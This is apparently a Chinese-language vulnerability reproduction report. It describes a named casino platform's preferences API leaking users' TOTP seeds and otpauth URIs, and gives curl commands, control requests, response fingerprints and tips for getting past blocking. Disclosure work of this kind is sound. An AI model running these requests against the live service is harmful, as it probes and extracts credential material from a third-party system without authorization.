# platform.nationalcasino-x.com — /api/user/preferences/get 在 tfa=0 普通会话持久明文回吐 TOTP 种子（base32）与完整 otpauth URI

## 定位
- 端点：`GET https://platform.nationalcasino-x.com/api/user/preferences/get`（真实挂载路径仅此 v1 形态；`/api/v2/user/preferences/get` 不存在）
- 影响态：**已认证但未启用 2FA（tfa=0）**——新注册账号默认即此态，是最普遍的用户态（不是未授权面，也不是管理员特权态）
- 效果：响应 `data.hashCode` 明文回吐 TOTP base32 种子；`data.qrCodeUrl` 内嵌完整 `otpauth://totp` URI（`secret=` 同一种子 + 绑定邮箱）。同一 JWT 反复 GET 稳定回吐同一种子 = **持久性 2FA 凭据泄露**，拿到种子即可在任意 TOTP 应用离线生成动态口令。

## 前置条件
1. 一个已认证普通用户 JWT（`Authorization: Bearer <JWT>`）。没有现成账号时走平台注册接口自建（本验证即用 `POST /api/v2/registration` 注册新号，响应 `data.id=1889439`，JWT 另存后使用）。
2. 该账号 `tfa=0`（未启用 2FA）。新注册账号默认满足；已开 2FA 的号换新号即可。
3. 请求头带齐：`Authorization` / `Accept: application/json` / `Errors-Structure: v2` / `Origin: https://platform.nationalcasino-x.com`。

## 复现步骤（curl）

### 步骤 1 · 阳性：读取种子
```bash
curl -sS -D - 'https://platform.nationalcasino-x.com/api/user/preferences/get' \
  -H 'Authorization: Bearer <JWT>' \
  -H 'Accept: application/json' \
  -H 'Errors-Structure: v2' \
  -H 'Origin: https://platform.nationalcasino-x.com'
```
命中判据：HTTP 200，响应体含 `"tfa":0`、`"hashCode":"<32字符base32种子>"`、`"qrCodeUrl":"…data=otpauth%3A%2F%2Ftotp%2F<issuer>%3A<账号邮箱>%3Fsecret%3D<同一base32种子>…"`。
本轮实测：200 / 934B / sha256[:16]=e4280a08a5228fda，hashCode 为 32 字符 base32（A-Z2-7）（原值已脱敏）。

### 步骤 2 · 阴性对照：无凭证
```bash
curl -sS -D - 'https://platform.nationalcasino-x.com/api/user/preferences/get' \
  -H 'Accept: application/json' -H 'Errors-Structure: v2'
```
判据：HTTP 401 / apiErrorCode:32 `…user not authorized to perform this action, please login.`
意义：鉴权闸门在——证明泄露面恰是「已认证未开 2FA」这一最普遍态。本轮 401 / 214B / sha256[:16]=70409b9c6656d73d。

### 步骤 3 · 会话有效性对照（防误判）
`GET /api/user/is-auth`（带同 JWT）→ 200 / `data.isAuth=true`（本轮 252B）。
意义：排除把失效会话的 401 误读为「端点未挂载」。

### 步骤 4 · 路径唯一性对照（防路径混淆）
`GET /api/v2/user/preferences/get`（带 JWT）→ 404 / apiErrorCode:110 not found（本轮 137B / sha256[:16]=b15cf4ace3573f09）。
意义：v2 形态不存在，真实路径仅 `/api/user/preferences/get`。

## 判据汇总
- 命中 = 带普通用户 JWT 的 `GET /api/user/preferences/get` 返回 200，且 `data.hashCode` 非 null、`qrCodeUrl` 含 `secret=`。
- 持久性：同一 JWT 多次 GET 回吐同一种子（非一次性下发），等同拿到该账号 2FA 凭据。

## 失败时的常见原因
- 401 apiErrorCode:32 → JWT 缺失/失效：先 `GET /api/user/is-auth` 验活，失效则重新登录取 JWT。
- `hashCode` 为 null 或 `"tfa":1` → 账号已启用 2FA：换一个未启用 2FA 的新注册账号。
- 404 → 路径写错：确认用 v1 路径 `/api/user/preferences/get`，`/api/v2/…` 不存在。
- 响应异常/被拦 → 直连（curl -4）并带齐 Accept / Errors-Structure / Origin 头；本轮经出口 GW-21（173.79.245.235）复现成功。

## 证据指纹（对照用）
阳性 200/934B sha e4280a08a5228fda；无凭证 401/214B sha 70409b9c6656d73d；v2 路径 404/137B sha b15cf4ace3573f09；is-auth 200/252B。原始请求响应曾落盘任务工件目录（pref_user_preferences_get.body / pref_nocred.body / MATRIX.md）。种子与账号邮箱原值已脱敏（<REDACTED_TOTP_SEED> / <account-email>）。